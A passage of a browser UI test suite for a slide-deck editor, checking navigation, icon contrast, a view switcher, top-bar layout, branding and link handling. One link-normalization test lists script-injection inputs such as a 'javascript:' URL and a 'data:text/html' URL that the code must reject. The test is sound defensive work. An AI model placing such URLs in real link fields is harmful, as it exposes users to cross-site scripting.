  { name: "click deletes that slide only; undo restores it", fn: async () => {
    const before = _m1RowTitles();
    _click(_tocRows()[1].querySelector("[data-testid='toc-slide-delete']"));
    await _waitFor(() => _tocRows().length === before.length - 1, 1500);
    const want = before.filter((_, i) => i !== 1).join("|");
    if (_m1RowTitles().join("|") !== want) throw new Error("wrong slide removed: " + _m1RowTitles().join("|"));
    await _m1Undo();
    await _waitFor(() => _tocRows().length === before.length, 1500);
    if (_m1RowTitles().join("|") !== before.join("|")) throw new Error("undo did not restore the slide list");
  }},
], { setup: _editorSetup });

uiSuite("meridian-CR07 Review cycle", [
  { name: "reviewed checkmark and review-cycle toggle render in the editor", fn: async () => {
    await _waitFor(() => _$("[data-testid='reviewed-toggle']") && _$("[data-testid='review-cycle-toggle']"), 2000);
  }},
  { name: "cycle on: arrows skip a reviewed slide; cycle off: arrows visit it again", fn: async () => {
    if (_tocRows().length < 3) throw new Error("need >=3 slide rows");
    const rt = () => _$("[data-testid='reviewed-toggle']");
    const cyc = () => _$("[data-testid='review-cycle-toggle']");
    const selIdx = () => _tocRows().findIndex((r) => r.getAttribute("aria-selected") === "true");
    try {
      await _m1ClickRow(1);
      if (rt().getAttribute("data-reviewed") !== "0") throw new Error("slide 2 already reviewed");
      _click(rt());
      await _waitFor(() => rt()?.getAttribute("data-reviewed") === "1", 1500);
      await _m1ClickRow(0);
      _click(cyc());
      await _waitFor(() => cyc()?.getAttribute("aria-pressed") === "true", 1500);
      document.activeElement?.blur?.();
      _key("ArrowRight");
      await _waitFor(() => selIdx() === 2, 1500).catch(() => { throw new Error("ArrowRight did not skip the reviewed slide (at row " + selIdx() + ")"); });
      _key("ArrowLeft");
      await _waitFor(() => selIdx() === 0, 1500).catch(() => { throw new Error("ArrowLeft did not skip the reviewed slide (at row " + selIdx() + ")"); });
      _click(cyc());
      await _waitFor(() => cyc()?.getAttribute("aria-pressed") === "false", 1500);
      document.activeElement?.blur?.();
      _key("ArrowRight");
      await _waitFor(() => selIdx() === 1, 1500).catch(() => { throw new Error("cycle off: ArrowRight did not visit slide 2 (at row " + selIdx() + ")"); });
    } finally {
      if (cyc()?.getAttribute("aria-pressed") === "true") _click(cyc());
      await _m1ClickRow(1);
      if (rt()?.getAttribute("data-reviewed") === "1") { _click(rt()); await _waitFor(() => rt()?.getAttribute("data-reviewed") === "0", 1500).catch(() => {}); }
    }
  }},
], { setup: _editorSetup });

// ── meridian-CR10 / meridian-CR11: fullscreen nav icons keep a visible chip
// on any slide background (light or dark), so they do not fade into the slide. ──
// Emoji glyphs must carry emoji presentation and a light colour: a text-style
// glyph draws in the inherited (dark, light-theme) text colour on the dark chip.
const _mrdIsLightTheme = () => { const h = _$("header"); const m = (h ? getComputedStyle(h).backgroundColor : "").match(/\d+/g); return !!m && (+m[0] + +m[1] + +m[2]) / 3 >= 128; };
const _mrdCheckNavGlyphs = async () => {
  for (const id of ["presenter-toggle", "student-toggle"]) {
    const el = await _waitFor(() => _$(`[data-testid='${id}']`), 2000);
    const sp = el.querySelector("span");
    if (!sp) throw new Error(`${id}: no glyph`);
    if (id !== "student-toggle" && !/️/.test(sp.textContent)) throw new Error(`${id}: glyph lacks emoji presentation (U+FE0F)`);
    const c = getComputedStyle(sp).color;
    if (c !== "rgb(255, 255, 255)") throw new Error(`${id}: glyph colour ${c} is not light`);
    const r = el.getBoundingClientRect();
    const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
    if (!hit || !el.contains(hit)) throw new Error(`${id}: covered by another element`);
  }
};
uiSuite("meridian-CR10-CR11 Nav Icon Contrast", [
  { name: "Enter fullscreen (Present)", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("f");
    await _waitFor(() => !_$("header"));
  }},
  { name: "gallery/presenter/edit nav buttons render with a non-transparent chip", fn: async () => {
    const ids = ["presenter-toggle", "present-edit-toggle"];
    for (const id of ids) {
      const el = await _waitFor(() => _$(`[data-testid='${id}']`), 2000);
      const bg = getComputedStyle(el).backgroundColor;
      // A transparent/near-transparent chip means the icon has no backing plate
      // and can vanish against a light slide (CR10/CR11's reported bug).
      if (!bg || bg === "rgba(0, 0, 0, 0)" || bg === "transparent") {
        throw new Error(`${id}: no backing chip (background=${bg})`);
      }
    }
  }},
  { name: "emoji nav glyphs are emoji-presentation and light in this app theme", fn: _mrdCheckNavGlyphs },
  { name: "edit icon stays visible on toggle (on/off, CR11's 'sometimes shows')", fn: async () => {
    const btn = await _waitFor(() => _$("[data-testid='present-edit-toggle']"), 2000);
    const bgOff = getComputedStyle(btn).backgroundColor;
    if (bgOff === "rgba(0, 0, 0, 0)" || bgOff === "transparent") throw new Error("edit icon has no chip while off");
    _click(btn);
    await _wait(120);
    const bgOn = getComputedStyle(btn).backgroundColor;
    if (bgOn === "rgba(0, 0, 0, 0)" || bgOn === "transparent") throw new Error("edit icon has no chip while on");
    _click(btn); // restore
    await _wait(120);
  }},
  { name: "Exit fullscreen", fn: async () => {
    _key("f");
    await _waitFor(() => _$("header"));
  }},
  { name: "emoji nav glyphs stay light in the other app theme too", fn: async () => {
    const before = _mrdIsLightTheme();
    document.activeElement?.blur(); await _wait(50);
    _key("d");
    await _waitFor(() => _mrdIsLightTheme() !== before, 2000);
    try {
      _key("f");
      await _waitFor(() => !_$("header"), 2000);
      await _mrdCheckNavGlyphs();
    } finally {
      if (!_$("header")) { _key("f"); await _waitFor(() => _$("header"), 2000); }
      document.activeElement?.blur(); await _wait(50);
      _key("d");
      await _waitFor(() => _mrdIsLightTheme() === before, 2000);
    }
  }},
]);

// ── meridian-CR13: editor|presenter|gallery view switcher next to Present ──
// One switch in three places — top bar (view-switch), gallery header
// (gallery-view-switch) and fullscreen controls (fs-view-switch) — all driven by
// SlidePanel's single view state. Each must be on top (elementFromPoint) where shown.
const _mrdSeg = (where, mode) => _$(`[data-testid='${where}-${mode}']`);
const _mrdActive = (where) => _$(`[data-testid='${where}'] button[aria-pressed='true']`)?.getAttribute("aria-label") || null;
const _mrdOnTop = (el, label) => {
  const r = el.getBoundingClientRect();
  const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
  if (!hit || !el.contains(hit)) throw new Error(`${label} is covered (elementFromPoint hit ${hit?.tagName || "nothing"})`);
};
const _mrdSwitchTo = async (where, mode) => {
  const btn = await _waitFor(() => _mrdSeg(where, mode), 2000);
  _mrdOnTop(btn, `${where}-${mode}`);
  _click(btn);
};
const _mrdGalleryOpen = () => !!_$("[data-testid='gallery-close']");
// Top-bar boundary values (CR13 fit tests below). The top bar fits itself to its
// own measured width, so forcing the header width stands in for a window resize.
// The density level (data-hdr-level 0..4) is a step function of that width, and
// fitHeader makes it monotone (a wider bar never gets a lower level). The steps
// depend on the title and the font, so the tests measure them: a coarse scan,
// then bisection to the exact 1 px edge of each step.
const _hdrFrames = () => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
const _hdrSettle = async (h, w) => {
  h.style.width = `${w}px`;
  for (let f = 0; f < 3; f++) await _hdrFrames();
  return h.dataset.hdrLevel;
};
// levels: Map width -> level of the widths measured so far. probe(w) settles at w
// and returns its level; each probe is added to levels. Returns the edges
// [{ w, from, to }]: w is the first width at level `to`, w - 1 is at `from`.
// A level change of more than one step inside one scan interval gives one edge
// per step. A level that drops as the width grows is an error in bad.
const _hdrEdges = async (levels, probe, bad) => {
  const edges = [];
  const xs = [...levels.keys()].sort((a, b) => a - b);
  for (let i = 1; i < xs.length; i++) {
    const a = xs[i - 1], b = xs[i], la = +levels.get(a), lb = +levels.get(b);
    if (lb < la) { bad.push(`level drops ${la}->${lb} from ${a}px to ${b}px`); continue; }
    for (let k = la + 1; k <= lb; k++) {
      let lo = a, hi = b;
      for (const [x, l] of levels) if (x > lo && x < hi) { if (+l < k) lo = x; else hi = x; }
      while (hi - lo > 1) {
        const mid = Math.floor((lo + hi) / 2);
        const l = await probe(mid);
        levels.set(mid, l);
        if (+l < k) lo = mid; else hi = mid;
      }
      if (!edges.some((e) => e.w === hi)) edges.push({ w: hi, from: levels.get(lo), to: levels.get(hi) });
    }
  }
  return edges;
};
uiSuite("meridian-CR13 View Switcher", [
  { name: "View switcher renders next to Present in the editor", fn: async () => {
    await _waitFor(() => _$("[data-testid='view-switch']") && _$("[data-testid='present-btn']"), 2000);
  }},
  { name: "Editor segment is the active view on load", fn: async () => {
    const btn = await _waitFor(() => _$("[data-testid='view-switch-editor']"), 2000);
    if (btn.getAttribute("aria-pressed") !== "true") throw new Error("editor segment not marked active");
  }},
  { name: "Switch glyphs use emoji presentation (no text-style glyph)", fn: async () => {
    const g = await _waitFor(() => _mrdSeg("view-switch", "gallery"), 2000);
    if (!/️/.test(g.textContent)) throw new Error("gallery glyph lacks U+FE0F");
  }},
  { name: "Deck title keeps readable width in the top bar", fn: async () => {
    const h = await _waitFor(() => _$("header"), 2000);
    const t = _$$("span", h).find((s) => s.title && s.title === s.textContent);
    if (!t) throw new Error("deck title not found in header");
    const w = t.getBoundingClientRect().width;
    const need = Math.min(100, t.scrollWidth);
    if (w < need) throw new Error(`deck title squeezed to ${Math.round(w)}px at ${window.innerWidth}px wide`);
    if (h.scrollWidth > h.clientWidth + 1) throw new Error(`header overflows (${h.scrollWidth} > ${h.clientWidth})`);
  }},
  { name: "Top bar fits on one line at every width 1024-1920 (level edges ±1 px, 64px grid up and down)", fn: async () => {
    // Boundary values in place of an 8 px sweep. Inside one level the bar content
    // is fixed: the same labels and gaps, and at level >= 1 the action group does
    // not shrink. Only the title (flex-shrink, ellipsis, min width) and the spacer
    // (flex 1) take the free width, and both only grow with it; at level 0 the
    // action group shrinks too, which also only eases as the width grows. So
    // each check is hardest at the narrowest width of a level: 1024 or a level
    // edge w (the first width at the new level). Check w - 1 (the widest width
    // of the level below), w and w + 1, and a 64 px grid up, then down on offset
    // widths (hysteresis) between the edges. Level 4 must show the whole title.
    const h = await _waitFor(() => _$("header"), 2000);
    const prev = h.style.width;
    const bad = [];
    const levels = new Map(), seen = new Set();
    const check = async (w) => {
      const lvl = await _hdrSettle(h, w);
      seen.add(w);
      const btns = _$$("button", h).filter((b) => b.offsetParent && !b.closest("[role='group']"));
      const minH = Math.min(...btns.map((b) => b.offsetHeight));
      const wrapped = btns.filter((b) => b.offsetHeight > minH + 8).map((b) => b.title || b.textContent.trim());
      const t = _$$("span", h).find((s) => s.title && s.title === s.textContent);
      const vs = _$("[data-testid='view-switch']", h);
      const hr = h.getBoundingClientRect(), vr = vs ? vs.getBoundingClientRect() : null;
      const errs = [];
      if (h.scrollWidth > h.clientWidth + 1) errs.push(`overflow ${h.scrollWidth}>${h.clientWidth}`);
      if (wrapped.length) errs.push(`wrapped: ${wrapped.join(", ")}`);
      if (!t || t.getBoundingClientRect().width < Math.min(120, t.scrollWidth) - 1) errs.push(`title ${t ? Math.round(t.getBoundingClientRect().width) : "missing"}px`);
      if (!vr || vr.width < 60 || vr.left < hr.left || vr.right > hr.right + 1) errs.push("view switch not fully shown");
      // Content that runs into the end padding does not change scrollWidth.
      const flow = Array.from(h.children).filter((e) => { const cs = getComputedStyle(e); return cs.display !== "none" && cs.position !== "absolute" && cs.position !== "fixed"; });
      const past = Math.max(...flow.map((e) => e.getBoundingClientRect().right)) - (hr.right - parseFloat(getComputedStyle(h).paddingRight));
      if (past > 1) errs.push(`content ${Math.round(past)}px into the end padding`);
      if (lvl === "4" && t && t.getBoundingClientRect().width < t.scrollWidth - 1) errs.push(`title cut to ${Math.round(t.getBoundingClientRect().width)}px at level 4`);
      if (errs.length) bad.push(`${w}px: ${errs.join("; ")}`);
      return lvl;
    };
    try {
      for (let w = 1024; w <= 1920; w += 64) levels.set(w, await check(w));
      for (let w = 1888; w >= 1056; w -= 64) levels.set(w, await check(w));
      levels.set(1024, await check(1024));
      // _hdrEdges checks each bisection probe, so w - 1 and w are always checked.
      const edges = await _hdrEdges(levels, check, bad);
      for (const e of edges) if (e.w + 1 <= 1920 && !seen.has(e.w + 1)) await check(e.w + 1);
    } finally {
      h.style.width = prev;
      await _hdrFrames();
    }
    if (bad.length) throw new Error(`${bad.length} widths fail — ${bad.slice(0, 4).join(" | ")}`);
  }},
  { name: "Gallery is reachable in one click from the editor", fn: async () => {
    await _mrdSwitchTo("view-switch", "gallery");
    await _waitFor(_mrdGalleryOpen, 2000);
    // The top bar re-reads the view state one render later (ribbon update).
    await _waitFor(() => _mrdActive("view-switch") === "Gallery", 2000).catch(() => { throw new Error("gallery segment not marked active after switch"); });
  }},
  { name: "Gallery header shows the switch on top, Gallery active", fn: async () => {
    await _waitFor(() => _$("[data-testid='gallery-view-switch']"), 2000);
    if (_mrdActive("gallery-view-switch") !== "Gallery") throw new Error(`gallery switch active=${_mrdActive("gallery-view-switch")}`);
    for (const m of ["editor", "presenter", "gallery"]) _mrdOnTop(_mrdSeg("gallery-view-switch", m), `gallery-view-switch-${m}`);
  }},
  { name: "Editor segment in the gallery returns to the editor", fn: async () => {
    await _mrdSwitchTo("gallery-view-switch", "editor");
    await _waitFor(() => !_mrdGalleryOpen() && _$("header"), 2000);
    await _waitFor(() => _mrdActive("view-switch") === "Editor", 2000).catch(() => { throw new Error("top switch not back on Editor"); });
  }},
  { name: "Presenter segment in the gallery enters fullscreen Present", fn: async () => {
    await _mrdSwitchTo("view-switch", "gallery");
    await _waitFor(_mrdGalleryOpen, 2000);
    await _mrdSwitchTo("gallery-view-switch", "presenter");
    await _waitFor(() => !_mrdGalleryOpen() && !_$("header"), 2000);
  }},
  { name: "Fullscreen shows the switch on top, Presenter active", fn: async () => {
    await _waitFor(() => _$("[data-testid='fs-view-switch']"), 2000);
    if (_mrdActive("fs-view-switch") !== "Presenter") throw new Error(`fs switch active=${_mrdActive("fs-view-switch")}`);
    for (const m of ["editor", "presenter", "gallery"]) _mrdOnTop(_mrdSeg("fs-view-switch", m), `fs-view-switch-${m}`);
  }},
  { name: "Gallery segment in fullscreen opens the gallery (Gallery active)", fn: async () => {
    await _mrdSwitchTo("fs-view-switch", "gallery");
    await _waitFor(_mrdGalleryOpen, 2000);
    if (_mrdActive("gallery-view-switch") !== "Gallery") throw new Error("gallery switch not on Gallery");
    await _mrdSwitchTo("gallery-view-switch", "presenter");
    await _waitFor(() => !_mrdGalleryOpen() && _mrdActive("fs-view-switch") === "Presenter", 2000);
  }},
  { name: "Editor segment in fullscreen exits to the editor", fn: async () => {
    await _mrdSwitchTo("fs-view-switch", "editor");
    await _waitFor(() => _$("header") && _mrdActive("view-switch") === "Editor", 2000);
  }},
  { name: "Presenter segment enters fullscreen Present", fn: async () => {
    const btn = await _waitFor(() => _$("[data-testid='view-switch-presenter']"), 2000);
    _click(btn);
    await _waitFor(() => !_$("header"), 2000);
  }},
  { name: "Exit fullscreen back to the editor (F key)", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("f");
    await _waitFor(() => _$("header"), 2000);
  }},
]);
// ── Sprint meridian (C3): split image alignment, accent 0, docked branding
// pane, toolbar room above, link badge placement ──────────────────────
const _mrdSvg = (w, h, color) =>
  `data:image/svg+xml,%3Csvg%20xmlns='http://www.w3.org/2000/svg'%20width='${w}'%20height='${h}'%3E%3Crect%20width='${w}'%20height='${h}'%20fill='%23${color}'/%3E%3C/svg%3E`;
const _mrdViewport = () => _$("[data-testid='slide-viewport']");
const _mrdFrame = () => new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve)));
const _mrdInject = async (blocks, extra, ready) => {
  const hooks = _hooks();
  if (typeof hooks.injectBlocks !== "function") throw new Error("injectBlocks test hook not exposed");
  hooks.injectBlocks(blocks, { layout: undefined, verticalAlign: undefined, padding: null, ...(extra || {}) });
  const el = await _waitFor(() => ready(_mrdViewport()), 3000);
  await _mrdFrame();
  return el;
};
const _mrdSetRange = (el, value) => {
  Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value").set.call(el, String(value));
  el.dispatchEvent(new Event("input", { bubbles: true }));
};
const _mrdOpenBranding = async () => {
  if (!_$("[data-testid='branding-panel']")) _click("[data-testid='brand-toggle']");
  return _waitFor(() => _$("[data-testid='branding-panel']"), 2000);
};
const _mrdCloseBranding = async () => {
  const close = _$("[data-testid='branding-panel-close']");
  if (close) _click(close);
  await _waitFor(() => !_$("[data-testid='branding-panel']"), 2000).catch(() => {});
};
// Undo every history step a test added, so branding edits do not leak.
const _mrdUndoTo = async (past) => {
  const hooks = _hooks();
  document.activeElement?.blur?.();
  for (let i = 0; i < 20 && hooks.getHistoryCounts && hooks.getHistoryCounts().past > past; i++) {
    _key("z", { ctrlKey: true });
    await _wait(60);
  }
};
const _mrdHover = async (el) => {
  el.dispatchEvent(new MouseEvent("mouseover", { bubbles: true }));
  await _mrdFrame();
};
const _mrdUnhover = async (el) => {
  el.dispatchEvent(new MouseEvent("mouseout", { bubbles: true, relatedTarget: document.body }));
  await _mrdFrame();
};

uiSuite("meridian-CR03 split image alignment", [
  { name: "CR03: image-left/right keep the image centred with the content column", fn: async () => {
    for (const layout of ["image-left", "image-right"]) {
      const marker = `CR03 ${layout}`;
      const img = await _mrdInject([
        { type: "heading", text: marker },
        { type: "bullets", items: ["One point", "Two point", "Three point"] },
        { type: "image", src: _mrdSvg(400, 300, "3b82f6") },
      ], { layout }, (vp) => vp?.textContent.includes(marker) && vp.querySelector("[data-split-image] img")?.naturalWidth > 0 ? vp.querySelector("[data-split-image]") : null);
      const con = _mrdViewport().querySelector("[data-split-content]");
      if (getComputedStyle(img).justifyContent !== "center") throw new Error(`${layout}: image column justify is ${getComputedStyle(img).justifyContent}`);
      if (!/center/.test(getComputedStyle(con).justifyContent)) throw new Error(`${layout}: content column justify is ${getComputedStyle(con).justifyContent}`);
      // The side image gets a measured height cap after first paint; poll until
      // the layout settles, then compare the two column centres.
      let m = null;
      const measure = () => {
        const ir = img.querySelector("img").getBoundingClientRect();
        const kids = Array.from(con.children).map((c) => c.getBoundingClientRect()).filter((r) => r.height > 0);
        m = { imageMid: (ir.top + ir.bottom) / 2, contentMid: (Math.min(...kids.map((r) => r.top)) + Math.max(...kids.map((r) => r.bottom))) / 2, gapTop: ir.top - img.getBoundingClientRect().top };
        return Math.abs(m.imageMid - m.contentMid) <= 3 && m.gapTop >= 4;
      };
      await _waitFor(measure, 2500).catch(() => {
        throw new Error(`${layout}: image centre ${m.imageMid.toFixed(1)} vs content centre ${m.contentMid.toFixed(1)}, top gap ${m.gapTop.toFixed(1)}`);
      });
    }
  }},
], { setup: _selectFirstModule });

uiSuite("meridian-CR08 branding accent zero", [
  { name: "CR08: accent height 0 removes the top line; the slider keeps 0", fn: async () => {
    const hooks = _hooks();
    const past = hooks.getHistoryCounts?.().past ?? 0;
    await _mrdInject([{ type: "heading", text: "CR08 accent" }], null, (vp) => vp?.textContent.includes("CR08 accent") ? vp : null);
    try {
      const panel = await _mrdOpenBranding();
      const range = panel.querySelector("[data-testid='branding-accent-height']");
      if (!range) throw new Error("accent height slider missing");
      _mrdSetRange(range, 6);
      const bar = await _waitFor(() => _mrdViewport().querySelector("[data-branding-accent]"), 2000).catch(() => null);
      if (!bar) throw new Error("accent bar not drawn at 6px");
      _mrdSetRange(range, 0);
      await _waitFor(() => !_mrdViewport().querySelector("[data-branding-accent]"), 2000)
        .catch(() => { throw new Error("accent bar still drawn at 0px"); });
      const live = _$("[data-testid='branding-accent-height']");
      if (live.value !== "0") throw new Error(`slider jumped to ${live.value} after 0`);
      if ((live.nextElementSibling?.textContent || "").trim() !== "0px") throw new Error(`label shows ${live.nextElementSibling?.textContent}`);
    } finally {
      await _mrdCloseBranding();
      await _mrdUndoTo(past);
    }
  }},
], { setup: _selectFirstModule });

uiSuite("meridian-CR09 branding side pane", [
  { name: "CR09: branding opens as a right pane beside the canvas and closes", fn: async () => {
    await _mrdCloseBranding();
    const before = _mrdViewport().getBoundingClientRect();
    const panel = await _mrdOpenBranding();
    await _mrdFrame();
    await _wait(150);
    try {
      if (window.innerWidth >= 768) {
        const p = panel.getBoundingClientRect();
        const c = _mrdViewport().getBoundingClientRect();
        if (panel.dataset.docked !== "right") throw new Error("panel is not docked right");
        if (p.left < c.right - 1) throw new Error(`pane left ${p.left.toFixed(0)} overlaps canvas right ${c.right.toFixed(0)}`);
        if (Math.abs(p.top - c.top) > 60 && p.top > c.top) throw new Error("pane is not beside the canvas");
        if (c.width >= before.width - 1) throw new Error("canvas did not resize for the pane");
        if (getComputedStyle(panel).overflowY !== "auto") throw new Error("pane does not scroll");
        if (document.documentElement.scrollWidth > window.innerWidth + 1) throw new Error("pane caused horizontal page scroll");
      }
      for (const sel of ["[data-testid='branding-accent-height']", "input[placeholder='Name / Company']", "input[placeholder='Tagline']"]) {
        if (!panel.querySelector(sel)) throw new Error(`control missing in pane: ${sel}`);
      }
    } finally {
      await _mrdCloseBranding();
    }
    if (_$("[data-testid='branding-panel']")) throw new Error("close control did not close the pane");
    await _waitFor(() => Math.abs(_mrdViewport().getBoundingClientRect().width - before.width) < 1.5, 2000)
      .catch(() => { throw new Error("canvas did not return to full width"); });
  }},
], { setup: _selectFirstModule });

// F3: every toolbar button and every editor overlay (✓ reviewed toggle,
// comment count) must be the top element at its own centre.
const _mrdCr15Clear = (bar, kind) => {
  const top = (el) => { const r = el.getBoundingClientRect(); const h = document.elementFromPoint((r.left + r.right) / 2, (r.top + r.bottom) / 2); return !!h && el.contains(h); };
  const where = kind ? kind + ": " : "";
  for (const b of bar.querySelectorAll("button")) if (!top(b)) throw new Error(`${where}toolbar button "${b.title || b.textContent}" is covered`);
  for (const o of document.querySelectorAll("[data-editor-overlay]")) if (!top(o)) throw new Error(`${where}editor overlay "${o.dataset.editorOverlay}" is covered`);
};
uiSuite("meridian-CR15 toolbar room above", [
  { name: "CR15: full-bleed image keeps its toolbar and popups inside the slide", fn: async () => {
    const block = await _mrdInject([{ type: "image", src: _mrdSvg(960, 540, "f59e0b") }], null,
      (vp) => { const b = vp?.querySelector("[data-block-type='image'] img"); return b?.naturalWidth > 0 ? vp.querySelector("[data-block-type='image']") : null; });
    await _mrdHover(block);
    try {
      const bar = await _waitFor(() => _mrdViewport().querySelector("[data-testid='block-hover-toolbar']"), 1500);
      const vp = _mrdViewport().getBoundingClientRect();
      const inView = (el) => { const r = el.getBoundingClientRect(); return r.top >= vp.top - 0.5 && r.bottom <= vp.bottom + 0.5 && r.left >= vp.left - 0.5 && r.right <= vp.right + 0.5; };
      if (bar.dataset.chromeInside !== "true" || !inView(bar)) throw new Error("toolbar is drawn above the slide edge");
      const hit = (el) => { const r = el.getBoundingClientRect(); const h = document.elementFromPoint((r.left + r.right) / 2, (r.top + r.bottom) / 2); return !!h && el.contains(h); };
      if (!hit(bar)) throw new Error("toolbar is not clickable");
      _mrdCr15Clear(bar);
      _click(bar.querySelector("button[title='Add link']"));
      const pop = await _waitFor(() => _$("[data-testid='block-link-popup']"), 1500);
      if (!inView(pop) || !hit(pop)) throw new Error("link popup is cut off or covered");
      _key("Escape");
      pop.querySelector("input")?.blur();
    } finally {
      await _mrdUnhover(block);
    }
  }},
  { name: "CR15: a normal slide keeps the toolbar outside the block top edge", fn: async () => {
    const block = await _mrdInject([{ type: "heading", text: "CR15 normal" }, { type: "text", text: "Body" }], null,
      (vp) => vp?.textContent.includes("CR15 normal") ? vp.querySelector("[data-block-type='heading']") : null);
    await _mrdHover(block);
    try {
      const bar = await _waitFor(() => _mrdViewport().querySelector("[data-testid='block-hover-toolbar']"), 1500);
      if (bar.dataset.chromeInside) throw new Error("toolbar moved inside on a block with room above");
      if (bar.getBoundingClientRect().top >= block.getBoundingClientRect().top) throw new Error("toolbar is not above the block");
      _mrdCr15Clear(bar);
    } finally {
      await _mrdUnhover(block);
    }
  }},
  { name: "F3: toolbar stays clear of the comment badge and reviewed toggle", fn: async () => {
    const extra = { comments: [{ id: "cr15-f3", text: "F3 badge", status: "open", createdAt: Date.now() }] };
    for (const [kind, blocks, sel] of [
      ["full-bleed", [{ type: "image", src: _mrdSvg(960, 540, "10b981") }], "[data-block-type='image']"],
      ["normal", [{ type: "heading", text: "CR15 F3 normal" }, { type: "text", text: "Body" }], "[data-block-type='heading']"],
    ]) {
      const block = await _mrdInject(blocks, extra, (vp) => (vp && _$("[data-editor-overlay='comments']") && vp.querySelector(sel)) || null);
      await _mrdHover(block);
      try {
        const bar = await _waitFor(() => _mrdViewport().querySelector("[data-testid='block-hover-toolbar']"), 1500);
        await _mrdFrame();
        _mrdCr15Clear(bar, kind);
      } finally {
        await _mrdUnhover(block);
      }
    }
    _hooks().injectBlocks([{ type: "text", text: "F3 done" }], { comments: [] });
  }},
], { setup: _selectFirstModule });

uiSuite("Link box input normalization", [
  { name: "bare domain, email and host:port get a scheme; unsafe schemes stay rejected", fn: async () => {
    const cases = [
      ["example.com", "https://example.com/"], ["  www.example.com/a ", "https://www.example.com/a"],
      ["me@example.com", "mailto:me@example.com"], ["example.com:8080/x", "https://example.com:8080/x"],
      ["https://example.org/p", "https://example.org/p"], ["", undefined], ["   ", undefined],
      ["javascript:alert(1)", undefined], ["data:text/html,x", undefined], ["\\\\host\\share", undefined],
    ];
    for (const [input, want] of cases) {
      const got = linkFromInput(input);
      if (got !== want) throw new Error(`linkFromInput(${JSON.stringify(input)}) = ${JSON.stringify(got)}, want ${JSON.stringify(want)}`);
    }
  }},
]);

uiSuite("Editor TOC toggle keys", [
  { name: "Ctrl+E focuses the search field, again hides the TOC, again shows it; AltGr+[ toggles the TOC", fn: async () => {
    try { document.activeElement?.blur?.(); } catch {}
    const tocShown = () => _$$(".concept-row").length > 0;
    const inField = () => !!document.activeElement && document.activeElement === _$("[data-testid='editor-search-input']");
    if (!tocShown()) throw new Error("TOC not shown at start");
    // v13.81: Ctrl+E with focus outside the field focuses it (TOC stays); in the
    // field it hides the TOC; with the TOC hidden it shows it and focuses the field.
    _key("e", { ctrlKey: true });
    await _waitFor(inField, 2000).catch(() => { throw new Error("Ctrl+E did not focus the search field"); });
    if (!tocShown()) throw new Error("Ctrl+E with focus outside the field hid the TOC");
    _key("e", { ctrlKey: true });
    await _waitFor(() => !tocShown(), 2000).catch(() => { throw new Error("Ctrl+E in the field did not hide the TOC"); });
    _key("e", { ctrlKey: true });
    await _waitFor(() => tocShown() && inField(), 2000).catch(() => { throw new Error("Ctrl+E did not show the TOC and focus the field"); });
    document.activeElement?.blur?.();
    for (const [key, opts, label] of [["[", { ctrlKey: true, altKey: true }, "AltGr+["]]) {
      _key(key, opts);
      await _waitFor(() => !tocShown(), 2000).catch(() => { throw new Error(label + " did not hide the TOC"); });
      _key(key, opts);
      await _waitFor(tocShown, 2000).catch(() => { throw new Error(label + " did not show the TOC again"); });
    }
  }},
], { setup: _selectFirstModule });

uiSuite("Cols layout block edits", [
  { name: "a link added to a right-column block is saved on that block", fn: async () => {
    const sel = "[data-cols-side='right'] [data-block-type='text']";
    const el = await _mrdInject([], { layout: "cols", L: [{ type: "heading", text: "Left col" }], R: [{ type: "text", text: "Right col text" }] }, (vp) => vp && vp.querySelector(sel));
    el.dispatchEvent(new MouseEvent("mouseover", { bubbles: true, relatedTarget: document.body }));
    const btn = await _waitFor(() => el.querySelector("[data-testid='block-hover-toolbar'] button[title='Add link']"), 2000);
    btn.click();
    const inp = await _waitFor(() => el.querySelector("[data-testid='block-link-popup'] input"), 2000);
    inp.value = "example.com/col";
    inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
    await _waitFor(() => { const n = _mrdViewport()?.querySelector(sel); return n && n.getAttribute("data-pdf-link") === "https://example.com/col"; }, 2000)
      .catch(() => { throw new Error("right-column block did not keep its link"); });
  }},
], { setup: _selectFirstModule });

uiSuite("meridian-CR17 link badge placement", [
  { name: "CR17: link badges sit just after the label text on every item kind", fn: async () => {
    const L = "https://example.com/x";
    const cases = {
      "icon-row": [{ type: "icon-row", cols: 2, items: [
        { icon: "MessageSquare", title: "ChatGPT", text: "chatgpt.com", link: L },
        { icon: "Box", title: "Docker Sandboxes", text: "docker.com/products/docker-sandboxes", link: L },
        { icon: "Cpu", title: "A long wrapped title that keeps going across the column width for sure", text: "sub", link: L },
      ] }],
      bullets: [{ type: "bullets", items: [{ text: "Short", link: L }, { text: "A much longer bullet line that wraps onto a second visual line so the badge must follow the last word of the text", link: L }, { text: "Iconed", icon: "Star", link: L }] }],
      grid: [{ type: "grid", cols: 2, items: [{ blocks: [{ type: "text", text: "Wide cell word", link: L }] }, { blocks: [{ type: "heading", text: "Heading in a wide cell", link: L }] }] }],
      text: [{ type: "text", text: "Block-level link on a plain text block", link: L }],
    };
    for (const [name, blocks] of Object.entries(cases)) {
      const want = blocks[0].items ? blocks[0].items.length : blocks.length;
      const placed = (vp) => {
        const all = vp ? Array.from(vp.querySelectorAll("[data-link-badge]")) : [];
        return all.length === want && all.every((b) => b.dataset.linkBadgePlaced === "text-end") ? all : null;
      };
      await _mrdInject(blocks, null, placed).catch(() => { throw new Error(`${name}: badges not placed at the text end`); });
      await _wait(150);
      // Re-query: a late re-render can replace the nodes found first.
      const badges = placed(_mrdViewport());
      if (!badges) throw new Error(`${name}: badges lost their text-end placement`);
      for (const b of badges) {
        const br = b.getBoundingClientRect();
        const rects = [];
        const walker = document.createTreeWalker(b.parentElement, NodeFilter.SHOW_TEXT);
        const range = document.createRange();
        for (let n = walker.nextNode(); n; n = walker.nextNode()) {
          if (b.contains(n) || !n.nodeValue.trim()) continue;
          range.selectNodeContents(n);
          rects.push(...Array.from(range.getClientRects()));
        }
        if (rects.some((r) => r.left < br.right - 0.5 && r.right > br.left + 0.5 && r.top < br.bottom - 0.5 && r.bottom > br.top + 0.5)) throw new Error(`${name}: badge overlaps text`);
        const sameLine = rects.filter((r) => r.top < br.bottom && r.bottom > br.top && r.right <= br.left + 1);
